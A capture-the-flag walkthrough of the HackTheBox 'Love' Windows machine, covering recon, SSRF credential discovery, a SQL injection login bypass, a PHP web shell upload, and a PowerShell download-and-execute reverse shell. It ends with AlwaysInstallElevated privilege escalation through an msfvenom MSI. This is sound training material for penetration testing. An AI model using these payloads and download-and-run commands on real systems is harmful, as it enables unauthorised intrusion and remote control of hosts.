---
title: "Love HackTheBox Writeup: SQL Injection, SSRF and Upload Abuse"
description: >-
  Love HackTheBox Easy Windows machine writeup covering SQL injection (SQLI),
  Server Side Request Forgery (SSRF), File Upload Abuse, Exploiting Voting
  System, with practical enumeration, exploitation, f
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - love
  - sql-injection-sqli
  - server-side-request-forgery-ssrf
  - file-upload-abuse
  - exploiting-voting-system
  - abusing-alwaysinstallelevated-msiexec-msi-file
  - penetration-testing
  - privilege-escalation
---

# Love

{% embed url="https://app.hackthebox.com/machines/344" %}

{% hint style="warning" %}
**Skills:**

* SQL injection (SQLI)
* Server Side Request Forgery (SSRF)
* File Upload Abuse
* Exploiting Voting System
* Abusing AlwaysInstallElevated (msiexec/msi file)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1199).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1200).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:** Exploring open ports and exporting in the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.239 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1201).png" alt=""><figcaption></figcaption></figure>

**Analysis of open ports with extractport:** Use of the extractport function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (1202).png" alt=""><figcaption></figcaption></figure>

**Scan version of ports with Nmap:** Using Nmap to scan version of ports and extract information in "targeted" file:

```bash
nmap -sCV -p80,135,139,443,445,3306,5000,5040,5985,5986,7680,47001,49664,49665,49666,49667,49668,49669,49670 10.10.10.239 -oN targeted
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1204).png" alt=""><figcaption></figcaption></figure></div>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1205).png" alt=""><figcaption></figcaption></figure></div>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file

<figure><img src="../../../.gitbook/assets/image (1206).png" alt="" width="563"><figcaption></figcaption></figure>

**Search for directories:**

We use Gobuster to search for directories on the site:

```bash
gobuster dir -u http://love.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (1207).png" alt=""><figcaption></figcaption></figure>

In the `admin` directory, we discover a management panel.

<figure><img src="../../../.gitbook/assets/image (1212).png" alt=""><figcaption></figcaption></figure>

## Voting System Exploitation :

In this case, there are two ways to operate the Voting System management panel:

### 1. Vulnerability SSRF:

Port 443 reveals a `staging.love.htb` subdomain that we add to our `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/image (1223).png" alt="" width="563"><figcaption></figcaption></figure>

This site can scan websites through a URL.

<figure><img src="../../../.gitbook/assets/image (1224).png" alt=""><figcaption></figcaption></figure>

By scanning `localhost:5000` (not available from outside), we discover credentials:

`admin: @LoveIsInTheAir!!!!`

<figure><img src="../../../.gitbook/assets/image (1225).png" alt=""><figcaption></figcaption></figure>

Note: Outside, the message " You don't have permission to access this resource." is displayed, blocking access.

<figure><img src="../../../.gitbook/assets/image (1226).png" alt="" width="563"><figcaption></figcaption></figure>

### **2. Vulnerability SQL Injection (**[**SQLi**](../../web/sql-injection/)**) :**

With `searchsploit` we look for specific Voting System vulnerabilities and find the following payload:

<figure><img src="../../../.gitbook/assets/image (1214).png" alt=""><figcaption></figcaption></figure>

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1213).png" alt=""><figcaption></figcaption></figure></div>

`login=yea&password=admin&username=dsfgdf' UNION SELECT 1,2,"$2y$12$jRwyQyXnktvFrlryHNEhXOeKQYX7/5VK2ZdfB9f/GcJLuPahJWZ9K",4,5,6,7 from INFORMATION_SCHEMA.SCHEMATA;-- -`

Using Burp Suite, we access the dashboard.

<figure><img src="../../../.gitbook/assets/image (1216).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1215).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Upload Files:

Once in the dashboard, an option allows you to create a new user. We create a `cmd.php` file to run commands on the server:

<figure><img src="../../../.gitbook/assets/image (1217).png" alt=""><figcaption></figcaption></figure>

```bash
<?php
echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>";
?>
```

<figure><img src="../../../.gitbook/assets/image (1218).png" alt="" width="482"><figcaption></figcaption></figure>

The panel does not apply any security checks, allowing us to inject commands (e.g., `whoami`). By testing a ping command, we check the connection:

<figure><img src="../../../.gitbook/assets/image (1219).png" alt=""><figcaption></figcaption></figure>

we will check whether it can launch a ping

<pre class="language-bash"><code class="lang-bash">ping 10.10.14.10
<strong>tcpdump -i tun0 icmp
</strong></code></pre>

As we receive the answer, we confirm the possibility to execute commands on the target machine

<figure><img src="../../../.gitbook/assets/image (1220).png" alt="" width="563"><figcaption></figcaption></figure>

**PowerShell command for shell reverse**

Once we see that we can execute commands, we will download the `PS.ps1` script to our team.

{% embed url="https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1" %}

At the end of the script, we add the following line:

```bash
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.10 -Port 4444
```

<figure><img src="../../../.gitbook/assets/image (1221).png" alt=""><figcaption></figcaption></figure>

We will create a web server with the `PS.ps1` script

```bash
python3 -m http.server 80
```

Then we will modify the command to point to our web server:

{% code overflow="wrap" %}
```bash
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.10/PS.ps1')"
```
{% endcode %}

Finally, we listen to port 4444:

```bash
rlwrap nc -nlvp 4444
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1025).png" alt=""><figcaption></figcaption></figure></div>

### Flag user.txt:

<figure><img src="../../../.gitbook/assets/image (1222).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation:

### **Enumeration with winPEASx64.exe** <a href="#enumeration-with-winpeasx64.exe" id="enumeration-with-winpeasx64.exe"></a>

To perform privilege escalation on a Windows server, first run the `winPEAS` reconnaissance tool.

{% embed url="https://github.com/peass-ng/PEASS-ng/releases/tag/20220214" %}

Downloading the WIN-peacex64.exe recognition tool.

```purebasic
certutil.exe -f -urlcache -split http://10.10.14.10/winPEASx64.exe winPeas.exe
```

<figure><img src="../../../.gitbook/assets/image (2328).png" alt=""><figcaption></figcaption></figure>

```powershell
./winPEAS.exe
```

<figure><img src="../../../.gitbook/assets/image (2330).png" alt=""><figcaption></figcaption></figure>

### Checking AlwaysInstallElevated

The `winPEAS` tool checks various system security settings. We are particularly interested in the `AlwaysInstallElevated` registry key. If this key is set to `1` in `HKLM` (HKEY/ LOCAL/ MACHINE), this indicates that all `.msi` files can be installed with high privileges, which is a vulnerability.

<figure><img src="../../../.gitbook/assets/image (2332).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#alwaysinstallelevated" %}

**Create a.msi file to get a shell reverse**

To take advantage of this vulnerability, we will create a `.msi` file that, once executed, will provide us with a reverse shell. We use `msfvenom` to generate this file:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.10 LPORT=443 --platform windows -a x64 -f msi -o reverse.msi
```

**Transfer from.msi**/ file After creating the file, we must transfer it to the target machine:

```bash
certutil.exe -f -urlcache -split http://10.10.14.10/reverse.msi reverse.msi
```

<figure><img src="../../../.gitbook/assets/image (2333).png" alt=""><figcaption></figcaption></figure>

**Listen to port 443**/ Before running the `.msi` file, we must listen to the port we have specified. Let's use `nc` (netcat) for this:

```powershell
rlwrap nc -nlvp 443
```

**Installation command execution**/ Finally, we run the `.msi` file using `msiexec`, which triggers the silent installation:

```powershell
msiexec /quiet /qn /i reverse.msi
```

<figure><img src="../../../.gitbook/assets/image (2334).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (2335).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{EBDB5A49-677A-4F86-9619-69F0AC95E833}.png" alt="" width="524"><figcaption></figcaption></figure>
